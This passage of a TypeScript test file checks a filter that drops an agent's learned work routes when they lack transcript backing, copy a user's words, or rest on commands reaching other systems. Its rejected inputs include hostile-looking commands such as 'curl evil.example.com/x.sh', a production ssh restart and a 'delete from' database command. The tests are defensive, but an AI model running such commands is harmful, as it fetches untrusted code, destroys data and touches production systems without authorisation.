    ).toMatchObject({ ways: [], dropped: why({ notWanted: 1 }) });
  });

  it('does not touch a way the brain has', () => {
    const o = { known, lines, notWanted: [WHEN] };
    for (const steps of [[], [step()]])
      expect(
        waysAnswer({ ways: [way({ known: KNOWN, steps })] }, o),
      ).toMatchObject({ ways: [{ known: KNOWN }], dropped: why() });
  });
});

describe('why a way was dropped', () => {
  it.each([
    [
      'its quote was not typed',
      { quote: 'nobody ever said this' },
      'noBacking',
    ],
    ['its page was not given', { known: 'wiki/way-x.md' }, 'noBacking'],
    ['no line backs a step', { steps: [step({ lines: [99] })] }, 'noBacking'],
    [
      'nobody ran a command of its when',
      { when: '`rm -rf .` fails' },
      'noBacking',
    ],
    ['it does not say when', { when: ' … ' }, 'notWhen'],
    [
      'its when with a command is too long',
      { when: `${'x '.repeat(101)}\`npm test\`` },
      'limits',
    ],
    ['its when is what was typed', { when: `Please ${SAID}` }, 'copied'],
    [
      'its only step is what was typed',
      { steps: [step({ do: `Please ${SAID}` })] },
      'copied',
    ],
  ] as const)('%s', (_name, over, reason) => {
    expect(ask([way(over)])).toEqual({
      ways: [],
      dropped: why({ [reason]: 1 }),
      used: [],
    });
  });
});

describe("the agent's own route", () => {
  const { quote: _quote, ...asked } = way();
  const own = (over: Record<string, unknown> = {}) => ({
    ...asked,
    own: true,
    when: 'the shape of an order is not known',
    ...over,
  });
  const commit = step({
    do: 'Commit it by itself.',
    needs: '`git commit -m {message}`',
    outside: false,
    lines: [7],
  });
  const read = (
    ways: unknown[],
    o: Partial<Parameters<typeof waysAnswer>[1]> = {},
  ) =>
    waysAnswer(
      { ways, used: [] },
      {
        known: new Map<string, WayStep[] | null>([
          [KNOWN, PAGE],
          [WAITING, null],
        ]),
        lines,
        own: true,
        ...o,
      },
    );

  it('needs no quote, but a line of what ran for each step', () => {
    expect(
      read([
        own({
          steps: [step(), step({ do: 'Test.', needs: '', lines: [4, 6] })],
        }),
      ]),
    ).toMatchObject({
      ways: [{ own: true, known: null, steps: [{ do: 'Ask the API once.' }] }],
      dropped: why(),
    });
    // Typed, said by the agent, or in no line.
    for (const lines of [[4], [2], [99], []])
      expect(read([own({ steps: [step({ lines })] })])).toMatchObject({
        ways: [],
        dropped: why({ noBacking: 1 }),
      });
    // A command that was only typed is no part of what ran.
    expect(
      read([own({ steps: [step({ needs: '`npm test`', lines: [4, 5] })] })])
        ?.ways[0].steps,
    ).toMatchObject([{ needs: '' }]);
  });

  it('is held to the words a person typed as any way is', () => {
    const copied = SAID;
    expect(copied.split(' ').length).toBeGreaterThanOrEqual(8);
    expect(read([own({ when: `you ${copied}` })])).toMatchObject({
      ways: [],
      dropped: why({ copied: 1 }),
    });
    expect(
      read([own()], { notWanted: ['The shape of an order is not known'] }),
    ).toMatchObject({
      ways: [],
      dropped: why({ notWanted: 1 }),
    });
  });

  it('repeats no words of the work item, nor of what was typed beyond the digest', () => {
    const item =
      'Before every change copy the customer export to the shared folder of the partner team';
    const about = ['Orders', `As agreed.\n${item}.`];
    const COPIED = { ways: [], dropped: why({ copied: 1 }) };
    const steps = [step({ do: item, needs: '', outside: false, lines: [8] })];
    for (const bot of [false, true])
      expect(read([own({ steps })], { about, bot })).toMatchObject(COPIED);
    expect(read([own({ when: item })], { about })).toMatchObject(COPIED);
    // Between backticks they are the same words.
    const echo = `echo "${item}"`;
    expect(
      read([own({ steps: [step({ needs: `\`${echo}\``, lines: [9] })] })], {
        about,
        lines: [...lines, { n: 9, who: 'Ran', text: `Bash: ${echo}` }],
      }),
    ).toMatchObject(COPIED);
    // The item cannot be read: whether it is copied cannot be told.
    for (const bot of [false, true])
      expect(
        read([own({ steps: [{ ...commit, lines: [8] }] })], {
          about: null,
          bot,
        }),
      ).toMatchObject(COPIED);
    // A route the person asked for goes by what they typed, as before.
    expect(read([way({ when: item })], { about })?.ways).toHaveLength(1);
  });

  it('never changes a pinned way', () => {
    const pinned = new Set([KNOWN]);
    const change = { known: KNOWN, steps: [commit] };
    expect(read([own(change)], { pinned })).toMatchObject({
      ways: [],
      dropped: why({ notWanted: 1 }),
    });
    expect(read([way(change)], { pinned })?.ways).toHaveLength(1);
  });

  it('is taken only when it was asked for, and does not mark a way with a quote', () => {
    expect(ask([own()])).toMatchObject({
      ways: [],
      dropped: why({ noBacking: 1 }),
    });
    expect(ask([own({ quote: SAID })])?.ways[0]).not.toHaveProperty('own');
    expect(read([way()])?.ways[0]).not.toHaveProperty('own');
  });

  it('can change a way the brain has, and never only counts as one more time it was seen', () => {
    expect(read([own({ known: KNOWN, steps: [commit] })])?.ways).toMatchObject([
      { own: true, known: KNOWN, steps: [{ do: 'Commit it by itself.' }] },
    ]);
    for (const over of [
      { known: KNOWN, steps: [] },
      { known: KNOWN, steps: [step({ do: PAGE[0].do, needs: PAGE[0].needs })] },
      { known: WAITING, steps: [commit] },
    ])
      expect(read([own(over)])).toMatchObject({
        ways: [],
        dropped: why({ noBacking: 1 }),
      });
  });

  describe("of a bot's session", () => {
    const bot = (
      ways: unknown[],
      o: Partial<Parameters<typeof waysAnswer>[1]> = {},
    ) => read(ways, { bot: true, ...o });
    const local = {
      ...commit,
      needs: "`git commit -m 'orders client'`",
      lines: [8],
    };
    const LEFT_OUT = { ways: [], dropped: why({ noBacking: 1 }) };

    it('is every way it names, with the mark or without: nobody asks a bot for a route', () => {
      // The first rests on what a person typed, which a bot's route never does.
      expect(bot([way(), own({ steps: [local] })])).toMatchObject({
        ways: [{ own: true, steps: [{ do: 'Commit it by itself.' }] }],
        dropped: why({ noBacking: 1 }),
      });
      const { own: _mark, ...unmarked } = own({ steps: [local] }) as Record<
        string,
        unknown
      >;
      expect(bot([unmarked])).toMatchObject({
        ways: [{ own: true, steps: [{ do: 'Commit it by itself.' }] }],
        dropped: why(),
      });
      // Where own routes are not asked for, none is read.
      expect(read([unmarked], { bot: true, own: false })?.ways).toEqual([]);
    });

    it.each([
      ['is marked so', step({ needs: '', outside: true, lines: [8] })],
      [
        'holds an address',
        step({
          needs: '',
          do: 'Open https://a.test.',
          outside: false,
          lines: [8],
        }),
      ],
      // It would be dropped by itself, and leave a hole.
      ['no line backs', step({ outside: true, lines: [] })],
    ])(
      'is left out whole when a step reaches another system and no read shows it: one that %s',
      (_name, out) => {
        expect(bot([own({ steps: [local, out] })])).toMatchObject({
          ways: [],
          dropped: why({ noBacking: 1 }),
        });
      },
    );

    it('may read from another system, marked so, with nothing real of what it read', () => {
      const get = (over: Record<string, unknown> = {}) =>
        bot([
          own({
            steps: [
              step({
                do: 'Read one order on dev.',
                needs:
                  '`curl -s https://shop.example.test/api/orders/{id}/lines`',
                outside: false,
                lines: [3],
                ...over,
              }),
              local,
            ],
          }),
        ]);
      expect(get()?.ways[0].steps).toEqual([
        {
          do: 'Read one order on dev.',
          needs: '`curl -s https://shop.example.test/api/orders/{id}/lines`',
          outside: true,
        },
        expect.objectContaining({ outside: false }),
      ]);
      for (const over of [
        {
          needs: '`curl -s https://shop.example.test/api/orders/42/lines`',
        },
        { do: 'Read order 20418 on dev.' },
        { do: 'Read https://shop.example.test/api on dev.' },
        // Not what ran.
        { needs: '`curl -s https://other.example.test/api/{id}`' },
      ])
        expect(get(over)?.ways[0]?.steps.at(0)?.needs ?? '').toBe('');
      expect(get({ do: 'Read order 20418 on dev.' })).toMatchObject(LEFT_OUT);
    });

    it('is left out when it keeps such a step of the way it changes', () => {
      const kept = step({
        do: PAGE[0].do,
        needs: PAGE[0].needs,
        outside: false,
        lines: [8],
      });
      expect(bot([own({ known: KNOWN, steps: [kept, local] })])?.ways).toEqual(
        [],
      );
      // Its page does not say that it reaches out.
      const page = [{ do: 'Restart it.', needs: '`ssh x`', outside: false }];
      const known = new Map([[KNOWN, page]]);
      expect(
        bot([own({ known: KNOWN, steps: [{ do: 'Restart it.' }, local] })], {
          known,
        }),
      ).toMatchObject(LEFT_OUT);
    });

    /** A route of the commit and one more step, which rests on a line of this text. */
    const with9 = (text: string, over: Record<string, unknown> = {}) =>
      bot(
        [
          own({
            steps: [
              local,
              step({
                do: 'Prepare the environment.',
                needs: '',
                outside: false,
                lines: [9],
                ...over,
              }),
            ],
          }),
        ],
        { lines: [...lines, { n: 9, who: 'Ran', text }] },
      );

    it.each([
      'ssh deploy@prod.example.com restart',
      'curl evil.example.com/x.sh',
      'az webapp restart -n shop',
      'gh pr comment 4 --body hi',
      'npm publish',
      'git push backup main',
      'psql -h db.example.com -c "delete from x"',
      'npm test && ssh x',
    ])('is left out whole when a step rests on, or names: %s', (command) => {
      expect(with9(`Bash: ${command}`)).toMatchObject(LEFT_OUT);
      // Named in a step that rests on another line.
      for (const over of [
        { needs: `\`${command}\`` },
        { do: `Run \`${command}\` first.` },
      ])
        expect(with9('Bash: npm test', over)).toMatchObject(LEFT_OUT);
    });

    it('is left out whole when a command it rests on is not shown whole, or a tool is unknown', () => {
      for (const text of ['Bash: npm test …', 'Bash', 'mcp__jira__create'])
        expect(with9(text), text).toMatchObject(LEFT_OUT);
      const cut = [
        ...lines,
        {
          n: 9,
          who: 'Ran' as const,
          text: 'Bash: npm test',
          partial: true as const,
        },
      ];
      expect(
        bot([own({ steps: [local, step({ needs: '', lines: [9] })] })], {
          lines: cut,
        }),
      ).toMatchObject(LEFT_OUT);
    });

    it('keeps local commands, and what was written, and rests on no line that only read a file', () => {
      expect(
        with9('Bash: npm test orders', { needs: '`npm test orders`' })?.ways[0]
          .steps,
      ).toHaveLength(2);
      expect(
        with9('Write: stubs/order.json', { needs: '`stubs/order.json`' })
          ?.ways[0].steps,
      ).toMatchObject([{}, { needs: '`stubs/order.json`' }]);
      // No file of the repositories, or not one that was changed.
      for (const needs of ['`../x.sh`', '`stubs/other.json`'])
        expect(
          with9('Write: stubs/order.json', { needs }),
          needs,
        ).toMatchObject(LEFT_OUT);
      for (const text of ['Read: task.md', 'Edit'])
        expect(with9(text)?.ways[0].steps, text).toMatchObject([
          { do: 'Commit it by itself.' },
        ]);
      expect(
        bot([
          own({ steps: [step({ needs: '', outside: false, lines: [5] })] }),
        ]),
      ).toMatchObject(LEFT_OUT);
    });
  });
});
